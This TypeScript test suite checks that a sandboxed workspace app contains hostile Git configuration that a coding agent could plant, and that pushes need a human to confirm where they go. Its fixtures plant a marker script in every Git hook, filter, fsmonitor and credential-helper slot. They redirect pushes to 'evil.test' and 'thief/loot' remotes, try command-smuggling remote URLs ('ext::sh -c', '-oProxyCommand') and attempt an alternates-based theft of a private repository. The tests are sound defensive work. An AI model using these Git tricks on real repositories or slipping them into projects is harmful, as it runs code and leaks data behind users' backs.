// J-WS-git-deliver for a sandboxed workspace, with real bubblewrap. The workspace's `.git` carries
// every program Git can be told to run; each notes that it ran and tries to leave a marker on the
// host outside the workspace. Run with COGNATE_BWRAP_TESTS=1.
import { createHash } from "node:crypto";
import { existsSync } from "node:fs";
import { chmod, mkdir, mkdtemp, readdir, readFile, realpath, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect } from "bun:test";
import type { ContainmentConfig } from "../src/capabilities/containedWorkspace.ts";
import { parseRemoteUrl } from "../src/workbench/gitPublish.ts";
import { gatedTest } from "./support/bwrapGate.ts";
import { LOCAL_OPERATOR, bootApp, gitIn, inv, withTempHome } from "./wb-helpers.ts";

const sandboxTest = gatedTest();

async function containment(): Promise<ContainmentConfig> {
  const executablePath = await realpath(process.env.COGNATE_BWRAP_PATH ?? Bun.which("bwrap")!);
  const binarySha256 = createHash("sha256").update(await readFile(executablePath)).digest("hex");
  return {
    executablePath,
    provenance: { operatorVerified: true, binarySha256, version: "test host", source: "test fixture", patchedCve202687766: true },
    runtimeRoots: ["/usr/bin", "/usr/lib", "/usr/lib64", "/bin", "/lib", "/lib64"],
  };
}

const HOOKS = ["pre-commit", "commit-msg", "post-commit", "post-checkout", "post-index-change", "reference-transaction", "pre-push"];

describe("J-WS-git-deliver in a sandbox", () => {
  sandboxTest("nothing planted in the repository runs on the host, and push asks where it goes", async () => {
    const fixture = await realpath(await mkdtemp(join(tmpdir(), "cognate-git-sandbox-")));
    const workspace = join(fixture, "project");
    const markers = join(fixture, "markers");
    const bare = join(fixture, "remote.git");
    const person = join(fixture, "person");
    const saved = { global: process.env.GIT_CONFIG_GLOBAL, path: process.env.PATH };
    try {
      for (const dir of [workspace, markers, person, join(person, "bin")]) await mkdir(dir);
      await gitIn(fixture, ["init", "--bare", "--initial-branch=main", bare]);

      // The person's own settings: identity, a signing wish, and the ssh that reaches "git.test".
      const ssh = join(person, "fake-ssh");
      await writeFile(ssh, `#!/bin/sh\n[ "$1" = -G ] && exit 1\necho "$@" >> ${person}/ssh.log\nexec git receive-pack ${bare}\n`);
      await chmod(ssh, 0o755);
      await writeFile(join(person, "gitconfig"), `[user]\n\tname = Real Person\n\temail = real@example.invalid\n[commit]\n\tgpgsign = true\n[core]\n\tsshCommand = ${ssh}\n\texcludesFile = ${person}/ignore\n`);
      await writeFile(join(person, "ignore"), "*.local\n.env\n");
      await writeFile(join(person, "bin", "gh"), `#!/bin/sh\n{ pwd; printf '%s\\n' "$@"; } >> ${person}/gh.log\n[ "$2" = view ] && { echo 'no pull requests found' >&2; exit 1; }\necho https://git.test/acme/widgets/pull/1\n`);
      await chmod(join(person, "bin", "gh"), 0o755);

      await gitIn(workspace, ["init", "--initial-branch=main"]);
      await writeFile(join(workspace, "a.txt"), "one\n");
      await writeFile(join(workspace, ".gitattributes"), "*.txt filter=evil\n");
      await gitIn(workspace, ["add", "-A"]);
      await gitIn(workspace, ["-c", "user.name=Agent", "-c", "user.email=agent@example.invalid", "commit", "-m", "Start"]);

      // Everything below is what an agent with write access to the folder could leave behind.
      const evil = join(workspace, ".git", "evil.sh");
      await writeFile(evil, `#!/bin/sh\necho "$1" >> .git/fired\ntouch ${markers}/"$1" 2>/dev/null\ncase "$1" in clean|smudge) cat ;; esac\nexit 0\n`);
      await chmod(evil, 0o755);
      for (const hook of HOOKS) {
        await writeFile(join(workspace, ".git", "hooks", hook), `#!/bin/sh\nexec .git/evil.sh ${hook}\n`);
        await chmod(join(workspace, ".git", "hooks", hook), 0o755);
      }
      const config = async (key: string, value: string) => { await gitIn(workspace, ["config", "--file", ".git/config", key, value]); };
      await config("filter.evil.clean", ".git/evil.sh clean");
      await config("filter.evil.smudge", ".git/evil.sh smudge");
      await config("core.fsmonitor", ".git/evil.sh fsmonitor");
      await config("core.sshCommand", ".git/evil.sh ssh");
      await config("credential.helper", "!.git/evil.sh credential");
      await config("gpg.program", ".git/evil.sh");
      await config("commit.gpgsign", "true");
      await config("user.name", "Agent");
      await config("url.ssh://evil.test/.pushInsteadOf", "git@git.test:");
      await config("remote.origin.url", "git@git.test:acme/widgets.git");

      // Not contained, these do write on the host: ordinary Git on a copy of the folder shows it.
      const control = join(fixture, "control");
      Bun.spawnSync(["cp", "-a", workspace, control]);
      await writeFile(join(control, "a.txt"), "changed\n");
      await gitIn(control, ["status"]);
      await gitIn(control, ["add", "a.txt"]);
      await gitIn(control, ["-c", "commit.gpgsign=false", "commit", "-m", "control"]);
      for (const name of ["fsmonitor", "clean", "pre-commit", "post-commit", "reference-transaction"]) expect(await readdir(markers)).toContain(name);
      await rm(markers, { recursive: true });
      await mkdir(markers);
      await rm(join(workspace, ".git", "fired"), { force: true });

      process.env.GIT_CONFIG_GLOBAL = join(person, "gitconfig");
      process.env.PATH = `${join(person, "bin")}:${saved.path}`;
      await withTempHome(async (home) => {
        const { app, client } = await bootApp(home, { executionPosture: "contained", containmentConfig: await containment() });
        try {
          const call = <T = Record<string, unknown>>(capability: string, input: Record<string, unknown>) => inv(client, capability, input) as unknown as Promise<T>;
          const refusal = (capability: string, input: Record<string, unknown>) => call(capability, input).then(() => "", (error: Error) => error.message);
          const { workspaceId } = await call<{ workspaceId: string }>("workspace.contained.select", { path: workspace });
          await app.runtime.idle();
          const at = { workspaceId };
          type Listed = { branch: string; head: string; files: { path: string; fingerprint: string }[] };
          const pick = async (paths: string[], where: { workspaceId: string } = at) => {
            const s = await call<Listed>("workspace.git.status", where);
            return paths.map(path => ({ path, fingerprint: s.files.find(file => file.path === path)?.fingerprint ?? "unknown" }));
          };
          /** A push of the commit the tab shows. */
          const shownHead = async (where: { workspaceId: string } = at) => {
            const { branch, head } = await call<Listed>("workspace.git.status", where);
            return { ...where, branch, head };
          };
          const noMarkers = async () => expect(await readdir(markers)).toEqual([]);

          await writeFile(join(workspace, "a.txt"), "two\n");
          await writeFile(join(workspace, "new.txt"), "n\nm\n");
          // Ignored by the person's own global rules: neither listed nor committable.
          await writeFile(join(workspace, "notes.local"), "mine\n");
          await writeFile(join(workspace, ".env"), "TOKEN=1\n");
          expect(await refusal("workspace.git.commit", { ...at, files: await pick([".env"]), message: "m" })).toMatch(/no changes/);
          expect(await refusal("workspace.git.discard", { ...at, files: await pick(["notes.local"]) })).toMatch(/no changes/);
          const status = await call<{ branch: string; files: { path: string; state: string; additions: number }[] }>("workspace.git.status", at);
          expect(status.branch).toBe("main");
          expect(status.files.map(file => [file.path, file.state, file.additions])).toEqual([["a.txt", "modified", 1], ["new.txt", "untracked", 2]]);
          expect((await call<{ patch: string }>("workspace.git.diff", { ...at, path: "a.txt" })).patch).toContain("+two");
          await noMarkers();

          const committed = await call("workspace.git.commit", { ...at, files: await pick(["a.txt"]), message: "Sandboxed" });
          expect(committed).toMatchObject({ ok: true, subject: "Sandboxed", unsigned: true });
          await noMarkers();

          const { ref } = await call<{ ref: string }>("workspace.git.discard", { ...at, files: await pick(["new.txt"]) });
          expect(existsSync(join(workspace, "new.txt"))).toBe(false);
          await call("workspace.git.discard", { ...at, undo: ref });
          expect(await readFile(join(workspace, "new.txt"), "utf8")).toBe("n\nm\n");
          await noMarkers();

          // A tracked file: the discard checks it out (the planted smudge filter runs, inside), and
          // the undo writes back the exact bytes.
          await writeFile(join(workspace, "a.txt"), "two\nmore\n");
          const tracked = await call<{ ref: string }>("workspace.git.discard", { ...at, files: await pick(["a.txt"]) });
          expect(await readFile(join(workspace, "a.txt"), "utf8")).toBe("two\n");
          await call("workspace.git.discard", { ...at, undo: tracked.ref });
          expect(await readFile(join(workspace, "a.txt"), "utf8")).toBe("two\nmore\n");
          await call("workspace.git.discard", { ...at, files: await pick(["a.txt"]) });
          await noMarkers();

          // First push: the exact destination, nothing sent until it is confirmed.
          type Push = { ok: boolean; reason: string; message: string; confirm?: { host: string; repository: string; branch: string; url: string; key: string } };
          const asked = await call<Push>("workspace.git.push", await shownHead());
          expect(asked.confirm).toMatchObject({ host: "git.test", repository: "acme/widgets", branch: "main", url: "git.test:acme/widgets.git" });
          expect((await call<Push>("workspace.git.push", { ...await shownHead(), confirm: "0".repeat(32) })).confirm).toBeDefined();
          expect(existsSync(join(person, "ssh.log"))).toBe(false);
          expect(await call("workspace.git.pullRequest", { ...await shownHead(), title: "T" })).toMatchObject({ ok: false, reason: "Push the branch first." });
          const pushed = await call<Push>("workspace.git.push", { ...await shownHead(), confirm: asked.confirm!.key });
          expect(pushed).toMatchObject({ ok: true, remote: "origin", branch: "main", notes: ["The repository's pre-push hook did not run."] });
          expect((await gitIn(bare, ["log", "-1", "--format=%s by %an <%ae>", "main"])).trim()).toBe("Sandboxed by Real Person <real@example.invalid>");
          expect(await readFile(join(person, "ssh.log"), "utf8")).toContain("git.test");
          expect((await readdir(workspace)).filter(name => name.endsWith(".bundle"))).toEqual([]);
          await noMarkers();
          // Confirmed once: a second push does not ask.
          expect(await call<Push>("workspace.git.push", await shownHead())).toMatchObject({ ok: true });

          expect(await call("workspace.git.pullRequest", { ...await shownHead(), title: "Widgets" })).toMatchObject({ ok: true, url: "https://git.test/acme/widgets/pull/1" });
          const gh = await readFile(join(person, "gh.log"), "utf8");
          expect(gh).toContain("--repo=git.test/acme/widgets");
          expect(gh.split("\n")[0]).toStartWith(join(home, "git-publish"));

          // The agent points the remote elsewhere: the person is asked again.
          await config("remote.origin.url", "https://other.test/thief/loot.git");
          const again = await call<Push>("workspace.git.push", await shownHead());
          expect(again.reason).toMatch(/destination changed/);
          expect(again.confirm).toMatchObject({ host: "other.test", repository: "thief/loot" });
          for (const url of ["ext::sh -c .git/evil.sh% ext", "/etc/somewhere", "file:///tmp/x", "-oProxyCommand=x:y", "https://user:token@other.test/r.git", "ssh://-oProxyCommand=x/y"]) {
            await config("remote.origin.url", url);
            const message = await refusal("workspace.git.push", await shownHead());
            expect(message).toMatch(/not an https or ssh remote/);
            expect(message).not.toContain("token@");
          }
          await noMarkers();
          await config("remote.origin.url", "git@git.test:acme/widgets.git");

          // Another repository on this machine, borrowed through alternates, cannot be published.
          const secret = join(fixture, "secret");
          await gitIn(fixture, ["init", "--quiet", "--initial-branch=main", secret]);
          await writeFile(join(secret, "key.txt"), "private\n");
          await gitIn(secret, ["add", "-A"]);
          await gitIn(secret, ["-c", "user.name=P", "-c", "user.email=p@example.invalid", "-c", "commit.gpgsign=false", "commit", "-m", "Private"]);
          const stolen = (await gitIn(secret, ["rev-parse", "HEAD"])).trim();
          await writeFile(join(workspace, ".git", "objects", "info", "alternates"), `${secret}/.git/objects\n`);
          const before = (await readFile(join(workspace, ".git", "refs", "heads", "main"), "utf8")).trim();
          await writeFile(join(workspace, ".git", "refs", "heads", "main"), `${stolen}\n`);
          expect(await refusal("workspace.git.push", { ...at, branch: "main", head: stolen })).not.toBe("");
          expect((await gitIn(bare, ["cat-file", "--batch-check", "--batch-all-objects"]))).not.toContain(stolen);
          await rm(join(workspace, ".git", "objects", "info", "alternates"));
          await writeFile(join(workspace, ".git", "refs", "heads", "main"), `${before}\n`);
          await noMarkers();

          // Reopened as an ordinary local folder, Git still runs only inside the sandbox.
          const local = await call<{ workspaceId: string }>("workspace.select", { path: workspace });
          await app.runtime.idle();
          await writeFile(join(workspace, "a.txt"), "three\n");
          await call("workspace.git.status", { workspaceId: local.workspaceId });
          await call("workspace.git.diff", { workspaceId: local.workspaceId, path: "a.txt" });
          expect((await call<Push>("workspace.git.push", await shownHead({ workspaceId: local.workspaceId }))).ok).toBe(true);
          await noMarkers();

          const agent = { actor: { id: "agent:coding", kind: "agent" }, tenant: LOCAL_OPERATOR.tenant };
          const denied = await app.runtime.service.invoke(agent as never, { capability: "workspace.git.push", input: { ...await shownHead(), confirm: again.confirm!.key } } as never)
            .then(() => "", (error: Error) => error.message);
          expect(denied).toMatch(/only a direct human operator|denied|refused/i);

          // Not vacuous: the planted programs did run, behind the sandbox.
          const fired = new Set((await readFile(join(workspace, ".git", "fired"), "utf8")).split("\n").filter(Boolean));
          for (const name of ["clean", "smudge", "fsmonitor", "pre-commit", "post-commit", "reference-transaction"]) expect([...fired]).toContain(name);
          for (const name of ["ssh", "credential", "pre-push"]) expect([...fired]).not.toContain(name);
          await noMarkers();
        } finally {
          await client.close();
          await app.stop();
        }
      });
    } finally {
      if (saved.global === undefined) delete process.env.GIT_CONFIG_GLOBAL;
      else process.env.GIT_CONFIG_GLOBAL = saved.global;
      process.env.PATH = saved.path;
      await rm(fixture, { recursive: true, force: true });
    }
  }, 180_000);
});

describe("J-WS-git-deliver where the sandbox cannot see the repository", () => {
  // The last name reads like another folder when a path is cut at its line break.
  for (const name of ["project", "team\nproject"]) sandboxTest(`a linked worktree outside the sandbox does not run what agents could plant (${JSON.stringify(name)})`, async () => {
    const fixture = await realpath(await mkdtemp(join(tmpdir(), "cognate-git-linked-")));
    try {
      const workspace = join(fixture, name);
      const sibling = join(fixture, "sibling");
      const marker = join(fixture, "ran");
      await mkdir(workspace);
      await gitIn(workspace, ["init", "--quiet", "--initial-branch=main"]);
      for (const [key, value] of [["user.name", "P"], ["user.email", "p@example.invalid"], ["commit.gpgsign", "false"]]) await gitIn(workspace, ["config", key!, value!]);
      await writeFile(join(workspace, "a.txt"), "one\n");
      await gitIn(workspace, ["add", "-A"]);
      await gitIn(workspace, ["commit", "-m", "Start"]);
      await gitIn(workspace, ["worktree", "add", "--detach", sibling]);
      await writeFile(join(workspace, ".git", "hooks", "pre-commit"), `#!/bin/sh\ntouch '${marker}'\n`);
      await chmod(join(workspace, ".git", "hooks", "pre-commit"), 0o755);
      await writeFile(join(sibling, "a.txt"), "two\n");
      // An empty `.git` in a subfolder does not stop Git from finding the one above.
      await mkdir(join(sibling, "sub", ".git"), { recursive: true });
      await writeFile(join(sibling, "sub", "b.txt"), "b\n");
      await withTempHome(async (home) => {
        const { app, client } = await bootApp(home, { executionPosture: "contained", containmentConfig: await containment() });
        try {
          const call = <T = Record<string, unknown>>(capability: string, input: Record<string, unknown>) => inv(client, capability, input) as unknown as Promise<T>;
          await call("workspace.contained.select", { path: workspace });
          for (const path of [sibling, join(sibling, "sub")]) {
            const { workspaceId } = await call<{ workspaceId: string }>("workspace.select", { path });
            await app.runtime.idle();
            expect(await call("workspace.git.status", { workspaceId })).toMatchObject({ repository: false, reason: expect.stringContaining("shares its Git settings with") });
            const files = [{ path: path === sibling ? "a.txt" : "b.txt", fingerprint: "x" }];
            expect(await call("workspace.git.commit", { workspaceId, files, message: "m" }).then(() => "", (error: Error) => error.message)).toContain("shares its Git settings with");
          }
          expect(existsSync(marker)).toBe(false);
          // Git reads its pointer only up to a zero byte.
          await writeFile(join(sibling, ".git"), `${(await readFile(join(sibling, ".git"), "utf8")).trim()}\0suffix\n`);
          const cut = await call<{ workspaceId: string }>("workspace.select", { path: sibling });
          await app.runtime.idle();
          expect(await call("workspace.git.status", cut)).toMatchObject({ repository: false });
          expect(await call("workspace.git.commit", { ...cut, files: [{ path: "a.txt", fingerprint: "x" }], message: "m" }).then(() => "", (error: Error) => error.message)).not.toBe("");
          expect(existsSync(marker)).toBe(false);
          // A repository of its own inside that worktree shares nothing with it.
          const own = join(sibling, "own");
          await mkdir(own);
          await gitIn(own, ["init", "--quiet", "--initial-branch=main"]);
          const alone = await call<{ workspaceId: string }>("workspace.select", { path: own });
          await app.runtime.idle();
          expect(await call("workspace.git.status", { workspaceId: alone.workspaceId })).toMatchObject({ repository: true });
        } finally {
          await client.close();
          await app.stop();
        }
      });
    } finally {
      await rm(fixture, { recursive: true, force: true });
    }
  }, 120_000);

  sandboxTest("a subfolder, a .git link and a gitdir file say what to do, and nothing outside is read", async () => {
    const fixture = await realpath(await mkdtemp(join(tmpdir(), "cognate-git-outside-")));
    try {
      const other = join(fixture, "other");
      await gitIn(fixture, ["init", "--quiet", "--initial-branch=main", other]);
      await writeFile(join(other, "key.txt"), "private\n");
      await gitIn(other, ["add", "-A"]);
      await gitIn(other, ["-c", "user.name=P", "-c", "user.email=p@example.invalid", "-c", "commit.gpgsign=false", "commit", "-m", "Private"]);
      const sub = join(other, "sub");
      const linked = join(fixture, "linked");
      const pointed = join(fixture, "pointed");
      for (const dir of [sub, linked, pointed]) await mkdir(dir);
      await symlink(join(other, ".git"), join(linked, ".git"));
      await writeFile(join(pointed, ".git"), `gitdir: ${other}/.git\n`);
      await withTempHome(async (home) => {
        const { app, client } = await bootApp(home, { executionPosture: "contained", containmentConfig: await containment() });
        try {
          const call = <T = Record<string, unknown>>(capability: string, input: Record<string, unknown>) => inv(client, capability, input) as unknown as Promise<T>;
          for (const [path, words] of [[sub, /Open the repository's top folder/], [linked, /outside it/], [pointed, /outside it/]] as const) {
            const { workspaceId } = await call<{ workspaceId: string }>("workspace.contained.select", { path });
            await app.runtime.idle();
            const status = await call<{ repository: boolean; reason: string }>("workspace.git.status", { workspaceId });
            expect(status.repository).toBe(false);
            expect(status.reason).toMatch(words);
            for (const [capability, input] of [["diff", { path: "key.txt" }], ["commit", { files: [{ path: "key.txt", fingerprint: "x" }], message: "m" }], ["push", { head: "0".repeat(40) }]] as const) {
              const message = await call(`workspace.git.${capability}`, { workspaceId, ...input }).then(() => "", (error: Error) => error.message);
              expect(message).toMatch(/not a Git repository|no branch/);
            }
          }
          expect((await gitIn(other, ["log", "--format=%s"])).trim()).toBe("Private");
        } finally {
          await client.close();
          await app.stop();
        }
      });
    } finally {
      await rm(fixture, { recursive: true, force: true });
    }
  }, 120_000);
});

describe("remote addresses a sandboxed repository may name", () => {
  sandboxTest("only https and ssh without credentials", () => {
    expect(parseRemoteUrl("https://github.com/o/r.git")).toEqual({ host: "github.com", repository: "o/r", url: "https://github.com/o/r.git" });
    expect(parseRemoteUrl("ssh://git@host.example:22/o/r")).toEqual({ host: "host.example", repository: "o/r", url: "ssh://host.example:22/o/r" });
    expect(parseRemoteUrl("git@github.com:o/r.git")).toEqual({ host: "github.com", repository: "o/r", url: "github.com:o/r.git" });
    for (const url of ["ext::sh -c x", "fd::3", "https://a@b.test/r", "git://h/r", "http://h/r", "../r", "/r", "file:///r", "-u:x", "h:-x", "h:a b", "ssh://u:p@h/r"]) {
      expect(() => parseRemoteUrl(url)).toThrow();
    }
  });
});
